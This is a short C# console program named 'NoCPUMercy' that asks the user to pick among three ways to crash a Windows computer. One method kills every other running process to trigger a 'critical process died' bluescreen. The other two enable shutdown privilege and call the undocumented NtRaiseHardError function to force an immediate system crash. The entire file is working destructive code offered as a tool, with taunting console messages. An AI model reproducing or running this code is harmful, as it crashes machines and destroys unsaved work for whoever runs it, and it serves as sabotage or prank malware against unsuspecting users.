using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

class Program
{
    [DllImport("ntdll.dll")]
    private static extern uint RtlAdjustPrivilege(int Privilege, bool bEnablePrivilege, bool IsThreadPrivilege, out bool PreviousValue);

    [DllImport("ntdll.dll")]
    private static extern uint NtRaiseHardError(uint ErrorStatus, uint NumberOfParameters, uint UnicodeStringParameterMask, IntPtr Parameters, uint ValidResponseOption, out uint Response);

    static void Main()
    {
        Console.Title = "NoCPUMercy";
        Console.WriteLine("[+] I'll have no absolute mercy for your little CPU.");
        Console.WriteLine("[+] Which method do you want to use?\r\n");

        Console.WriteLine("{1} Critical process died");
        Console.WriteLine("{2} Kernel Exploit 1");
        Console.WriteLine("{3} Kernel Exploit 2");

        int input = 0;

        do
        {
            input = int.Parse(Console.ReadLine());
        }
        while (input <= 0 || input > 3);

        switch (input)
        {
            case 1:
                foreach (Process process in Process.GetProcesses())
                {
                    try
                    {
                        if (process.Id != Process.GetCurrentProcess().Id)
                        {
                            try
                            {
                                process.PriorityClass = ProcessPriorityClass.BelowNormal;
                            }
                            catch
                            {

                            }

                            try
                            {
                                process.Kill();
                            }
                            catch
                            {

                            }
                        }
                    }
                    catch
                    {

                    }
                }

                break;
            case 2:
                Boolean t1;
                uint t2;

                RtlAdjustPrivilege(19, true, false, out t1);
                NtRaiseHardError(0xc0000022, 0, 0, IntPtr.Zero, 6, out t2);

                break;
            case 3:
                Boolean t3;
                uint t4;

                RtlAdjustPrivilege(19, true, false, out t3);
                NtRaiseHardError(0xc0000420, 0, 0, IntPtr.Zero, 6, out t4);

                break;
        }
    }
}